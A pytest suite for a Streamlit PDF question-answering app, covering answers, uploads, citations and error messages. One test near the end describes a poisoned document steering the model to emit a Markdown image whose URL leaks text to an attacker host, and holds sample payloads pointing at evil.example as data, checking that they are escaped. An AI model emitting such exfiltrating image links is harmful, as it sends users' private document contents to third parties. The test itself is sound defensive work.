"""Tests for the Streamlit app, driven headlessly with ``streamlit.testing``."""

import re
from pathlib import Path

import pytest
import streamlit as st
from streamlit.testing.v1 import AppTest

from pdfrag import db, factory
from pdfrag.config import Settings
from pdfrag.db import DatabaseUnavailable
from pdfrag.ingest import ingest_path
from pdfrag.llm import LLMUnavailable
from pdfrag.prompt import NOT_FOUND
from tests.conftest import TEST_SCHEMA
from tests.stubs import StubEmbedder, StubGenerator

APP = Path(__file__).resolve().parents[1] / "app" / "streamlit_app.py"
TIMEOUT = 30

VOLCANO = "Volcanoes erupt molten basalt lava from deep magma chambers beneath the crust."
GLACIER = "Glaciers carve wide valleys as compacted ice creeps slowly downhill."
VOLCANO_Q = "Volcanoes erupt molten basalt lava from deep magma chambers?"


class FailingGenerator:
    def __init__(self, model: str):
        self.model = model

    def stream(self, messages):
        raise LLMUnavailable(self.model, "connection refused")
        yield  # pragma: no cover


@pytest.fixture(autouse=True)
def clear_cache():
    st.cache_resource.clear()
    yield
    st.cache_resource.clear()


@pytest.fixture
def stubs(monkeypatch):
    """Stub models; returns the generator the app will use."""
    generator = StubGenerator(["Basalt lava ", "erupts [1]."])
    monkeypatch.setattr(factory, "make_embedder", lambda settings: StubEmbedder())
    monkeypatch.setattr(factory, "make_generator", lambda settings: generator)
    monkeypatch.setattr(factory, "make_scanner", lambda settings: None)
    return generator


@pytest.fixture
def app_conns():
    """Connections the app opened; closed after the test."""
    conns = []
    yield conns
    for conn in conns:
        conn.close()


@pytest.fixture
def test_db(db_conn, monkeypatch, app_conns):
    """Point ``factory.open_db`` at the (empty) ``rag_test`` schema."""
    url = Settings.from_env().database_url

    def open_db(settings, schema=None, dim=384):
        conn = db.connect(url, TEST_SCHEMA)
        app_conns.append(conn)
        return conn

    monkeypatch.setattr(factory, "open_db", open_db)
    return db_conn


@pytest.fixture
def geo(test_db, tmp_pdf_factory):
    path = tmp_pdf_factory("geo.pdf", [VOLCANO, GLACIER])
    report = ingest_path(test_db, path, StubEmbedder(), Settings.from_env({}))[0]
    assert report.status == "ingested"
    return test_db


def run_app() -> AppTest:
    at = AppTest.from_file(str(APP), default_timeout=TIMEOUT)
    at.run()
    assert not at.exception, at.exception
    return at


def ask(at: AppTest, question: str) -> AppTest:
    at.chat_input[0].set_value(question).run()
    assert not at.exception, at.exception
    return at


def texts(elements) -> str:
    return "\n".join(str(e.value) for e in elements)


@pytest.mark.db
def test_answer_streams_and_sources_expand(geo, stubs):
    at = ask(run_app(), VOLCANO_Q)
    # The answer is Markdown-escaped: "[1]." is sent as "\\[1\\]\\." and renders as "[1].".
    assert "Basalt lava erupts \\[1\\]\\." in texts(at.markdown)
    labels = [e.label for e in at.expander]
    assert "[1] geo.pdf p.1" in labels
    assert VOLCANO in texts(at.expander[labels.index("[1] geo.pdf p.1")].text)
    assert not at.warning
    assert stubs.calls == 1


@pytest.mark.db
def test_upload_saves_and_ingests(test_db, stubs, tmp_path, tmp_pdf_factory, monkeypatch):
    uploads = tmp_path / "uploads"
    monkeypatch.setenv("RAG_UPLOAD_DIR", str(uploads))
    pdf = tmp_pdf_factory("volcano.pdf", [VOLCANO]).read_bytes()
    at = run_app()
    at.sidebar.file_uploader[0].set_value(
        [("volcano.pdf", pdf, "application/pdf"), ("broken.pdf", b"not a pdf", "application/pdf")]
    )
    at.sidebar.button[0].click().run()
    assert not at.exception, at.exception
    assert (uploads / "volcano.pdf").read_bytes() == pdf
    assert "ingested volcano.pdf (1 chunks)" in texts(at.sidebar.success)
    assert "error broken.pdf: " in texts(at.sidebar.error)
    assert at.sidebar.selectbox[0].options == ["All files", "volcano.pdf"]


@pytest.mark.db
def test_not_found_shows_info_box(geo, stubs):
    at = ask(run_app(), "Quarterly payroll taxation rules?")
    assert NOT_FOUND in texts(at.info)
    assert not at.expander
    assert stubs.calls == 0


@pytest.mark.db
def test_unsupported_answer_shows_warning(geo, stubs, monkeypatch):
    monkeypatch.setattr(factory, "make_generator", lambda settings: StubGenerator(["Lava [9]."]))
    at = ask(run_app(), VOLCANO_Q)
    assert "no valid citations" in texts(at.warning)
    assert not at.expander


@pytest.mark.db
def test_file_selector_lists_ingested_files_and_filters(geo, stubs, tmp_pdf_factory):
    other = tmp_pdf_factory("other.pdf", [VOLCANO])
    ingest_path(geo, other, StubEmbedder(), Settings.from_env({}))
    at = run_app()
    selector = at.sidebar.selectbox[0]
    assert selector.options == ["All files", "geo.pdf", "other.pdf"]
    selector.set_value("other.pdf").run()
    at = ask(at, VOLCANO_Q)
    assert [e.label for e in at.expander] == ["[1] other.pdf p.1"]


@pytest.mark.db
def test_empty_database_prompts_to_upload(test_db, stubs):
    at = ask(run_app(), VOLCANO_Q)
    assert "No documents ingested yet" in texts(at.info)
    assert stubs.calls == 0


def test_database_down_shows_cli_message(stubs, monkeypatch):
    def down(settings, schema=None, dim=384):
        raise DatabaseUnavailable(settings.database_url)

    monkeypatch.setattr(factory, "open_db", down)
    at = run_app()
    assert "docker compose up -d" in texts(at.error)


@pytest.mark.db
def test_llm_down_shows_cli_message(geo, stubs, monkeypatch):
    monkeypatch.setattr(
        factory, "make_generator", lambda settings: FailingGenerator(settings.llm_model)
    )
    at = ask(run_app(), VOLCANO_Q)
    assert "ollama pull qwen3:8b" in texts(at.error)


@pytest.mark.db
def test_answer_markdown_is_escaped_so_links_and_images_never_render(geo, monkeypatch):
    # A poisoned document could make the model emit an image whose URL carries
    # document text to another server; the browser would fetch it on render.
    tokens = ["Basalt lava erupts [1]. ", "![x](http://evil.example/leak?d=secret) ",
              "[click](http://evil.example) <img src=x> `code` *bold*"]
    generator = StubGenerator(tokens)
    monkeypatch.setattr(factory, "make_embedder", lambda settings: StubEmbedder())
    monkeypatch.setattr(factory, "make_generator", lambda settings: generator)
    monkeypatch.setattr(factory, "make_scanner", lambda settings: None)
    at = ask(run_app(), VOLCANO_Q)
    body = texts(at.markdown)
    assert "evil\\.example" in body  # still shown, as plain text
    unescaped_only = re.sub(r"\\.", "", body)  # drop every backslash-escaped char
    for special in "![]()<>`*":
        assert special not in unescaped_only, special
    assert "\\!\\[x\\]\\(http" in body


def test_streamlit_server_binds_to_localhost_only():
    import tomllib

    config = tomllib.loads((APP.parents[1] / ".streamlit" / "config.toml").read_text(encoding="utf-8"))
    assert config["server"]["address"] == "127.0.0.1"
    assert config["server"].get("enableXsrfProtection", True) is True
